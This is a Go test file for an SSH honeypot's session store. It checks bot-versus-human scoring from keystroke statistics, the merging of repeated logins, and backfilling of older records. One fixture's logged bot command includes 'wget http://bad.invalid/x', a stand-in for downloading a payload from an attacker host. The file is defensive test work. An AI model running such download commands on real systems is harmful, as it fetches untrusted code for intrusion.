package store

import (
	"context"
	"slices"
	"testing"
	"time"

	"github.com/tstromberg/confuSSHion/pkg/ingest"
	"github.com/tstromberg/confuSSHion/pkg/master/badges"
)

func TestHumanoidPersistenceSupersessionAndQuery(t *testing.T) {
	ctx := context.Background()
	st, err := Open(ctx, "")
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() {
		if cErr := st.Close(); cErr != nil {
			t.Errorf("close store: %v", cErr)
		}
	})

	now := time.Now().UTC().Truncate(time.Second)

	// Ingest a standard bot session.
	botID, _, err := st.IngestSession(ctx, &ingest.SessionBundle{
		Sensor:        "s1",
		SID:           "bot-01",
		Env:           "solaris11",
		Hostname:      "sparky-t4",
		OS:            "Oracle Solaris 11.2",
		User:          "root",
		AuthMethod:    "password",
		Password:      "123456",
		ClientVersion: "SSH-2.0-libssh2_1.8.0",
		RemoteIP:      "203.0.113.10",
		StartTime:     now,
		EndTime:       now.Add(3 * time.Second),
		Keystrokes:    &ingest.KeystrokeStats{TotalReads: 1, BurstReads: 1, PastedLines: 1},
		Events: []ingest.Event{
			{TS: now, Kind: "cmd", Input: "uname -m; lscpu; apt-get update; wget http://bad.invalid/x"},
		},
	})
	if err != nil {
		t.Fatal(err)
	}

	// Ingest a human session in two merged logins (supersession).
	humanID, _, err := st.IngestSession(ctx, &ingest.SessionBundle{
		Sensor:        "s1",
		SID:           "human-01a",
		Env:           "solaris11",
		Hostname:      "sparky-t4",
		OS:            "Oracle Solaris 11.2",
		User:          "admin",
		AuthMethod:    "password",
		Password:      "hunter2",
		ClientVersion: "SSH-2.0-OpenSSH_9.9",
		RemoteIP:      "198.51.100.55",
		StartTime:     now.Add(10 * time.Second),
		EndTime:       now.Add(25 * time.Second),
		Keystrokes: &ingest.KeystrokeStats{
			TotalReads:      20,
			SingleCharReads: 20,
			Keystrokes:      20,
			Backspaces:      2,
			EditResumes:     1,
			IKISamples:      18,
			MedianIKIMS:     180,
			MeanIKIMS:       200,
			StddevIKIMS:     90,
			CVMilli:         450,
			BurstPauses:     2,
			ThinkSamples:    2,
			MedianThinkMS:   2200,
		},
		Events: []ingest.Event{
			{TS: now.Add(12 * time.Second), Kind: "cmd", Input: "sl", Output: "-bash: sl: command not found\n", ExitCode: 127},
			{TS: now.Add(14 * time.Second), Kind: "cmd", Input: "ls", Output: "readme_sparc.txt\n"},
		},
	})
	if err != nil {
		t.Fatal(err)
	}

	mergedID, _, err := st.IngestSession(ctx, &ingest.SessionBundle{
		Sensor:        "s1",
		SID:           "human-01b",
		Env:           "solaris11",
		Hostname:      "sparky-t4",
		OS:            "Oracle Solaris 11.2",
		User:          "admin",
		AuthMethod:    "password",
		Password:      "hunter2",
		ClientVersion: "SSH-2.0-OpenSSH_9.9",
		RemoteIP:      "198.51.100.55",
		StartTime:     now.Add(40 * time.Second),
		EndTime:       now.Add(55 * time.Second),
		Keystrokes: &ingest.KeystrokeStats{
			TotalReads:      15,
			SingleCharReads: 15,
			Keystrokes:      15,
			Backspaces:      1,
			ArrowKeys:       2,
			IKISamples:      12,
			MedianIKIMS:     200,
			MeanIKIMS:       220,
			StddevIKIMS:     100,
			CVMilli:         454,
		},
		Events: []ingest.Event{
			{TS: now.Add(45 * time.Second), Kind: "cmd", Input: "cat readme_sparc.txt", Output: "hello\n"},
		},
	})
	if err != nil {
		t.Fatal(err)
	}
	if mergedID != humanID {
		t.Fatalf("expected supersession merge into %s, got %s", humanID, mergedID)
	}

	gotHuman, err := st.GetSession(ctx, humanID)
	if err != nil {
		t.Fatal(err)
	}
	if !gotHuman.IsHumanoid || gotHuman.HumanoidScore < 70 {
		t.Fatalf("expected humanoid session score>=70, got humanoid=%v score=%d signals=%v",
			gotHuman.IsHumanoid, gotHuman.HumanoidScore, gotHuman.HumanoidSignals)
	}
	if !slices.Contains(gotHuman.Badges, badges.BadgeHumanoid) {
		t.Errorf("expected HUMANOID badge in %v", gotHuman.Badges)
	}
	if gotHuman.Keystrokes == nil || gotHuman.Keystrokes.Backspaces != 3 || gotHuman.Keystrokes.ArrowKeys != 2 {
		t.Errorf("merged keystrokes not preserved: %+v", gotHuman.Keystrokes)
	}

	gotBot, err := st.GetSession(ctx, botID)
	if err != nil {
		t.Fatal(err)
	}
	if gotBot.IsHumanoid || slices.Contains(gotBot.Badges, badges.BadgeHumanoid) {
		t.Errorf("bot session should not be humanoid: score=%d badges=%v", gotBot.HumanoidScore, gotBot.Badges)
	}

	humans, err := st.ListSessions(ctx, &SessionFilter{HumanoidOnly: true, Sort: "human", Limit: 10})
	if err != nil {
		t.Fatal(err)
	}
	if len(humans) != 1 || humans[0].ID != humanID {
		t.Fatalf("HumanoidOnly query returned %d sessions, want only %s", len(humans), humanID)
	}
}

func TestHumanoidBackfill(t *testing.T) {
	ctx := context.Background()
	st, err := Open(ctx, "")
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() {
		if cErr := st.Close(); cErr != nil {
			t.Errorf("close store: %v", cErr)
		}
	})

	now := time.Now().UTC().Truncate(time.Second)
	id, _, err := st.IngestSession(ctx, &ingest.SessionBundle{
		Sensor:        "legacy",
		SID:           "legacy-human",
		Env:           "solaris11",
		Hostname:      "sparky-t4",
		OS:            "Oracle Solaris 11.2",
		User:          "guest",
		AuthMethod:    "password",
		ClientVersion: "SSH-2.0-OpenSSH_9.8",
		RemoteIP:      "198.51.100.88",
		StartTime:     now,
		EndTime:       now.Add(25 * time.Second),
		SSHRequests: []ingest.SSHRequest{
			{TS: now, Type: "pty-req", Value: "term=xterm-256color width=144 height=42"},
			{TS: now.Add(6 * time.Second), Type: "window-change", Value: "width=160 height=48"},
		},
		Events: []ingest.Event{
			{TS: now.Add(2 * time.Second), Kind: "cmd", Input: "whami", Output: "-bash: whami: command not found\n", ExitCode: 127},
			{TS: now.Add(4 * time.Second), Kind: "cmd", Input: "whoami", Output: "guest\n"},
			{TS: now.Add(9 * time.Second), Kind: "cmd", Input: "ls", Output: "secret_diary.txt\n"},
			{TS: now.Add(18 * time.Second), Kind: "cmd", Input: "cat secret_diary.txt", Output: "hi\n"},
		},
	})
	if err != nil {
		t.Fatal(err)
	}

	// Simulate an older DB before humanoid_score and marker existed.
	if _, err := st.db.ExecContext(ctx, `UPDATE sessions SET humanoid_score = 0, humanoid_signals = '' WHERE id = ?`, id); err != nil {
		t.Fatal(err)
	}
	if _, err := st.db.ExecContext(ctx, `DELETE FROM session_badges WHERE session_id = ? AND badge = ?`, id, badges.BadgeHumanoid); err != nil {
		t.Fatal(err)
	}
	if _, err := st.db.ExecContext(ctx, `DELETE FROM master_meta WHERE key = ?`, humanoidBackfillVersionKey); err != nil {
		t.Fatal(err)
	}

	if err := st.backfillHumanoid(ctx); err != nil {
		t.Fatal(err)
	}

	sess, err := st.GetSession(ctx, id)
	if err != nil {
		t.Fatal(err)
	}
	if !sess.IsHumanoid || !slices.Contains(sess.Badges, badges.BadgeHumanoid) {
		t.Fatalf("backfill failed to flag historical human: score=%d signals=%v badges=%v",
			sess.HumanoidScore, sess.HumanoidSignals, sess.Badges)
	}
}
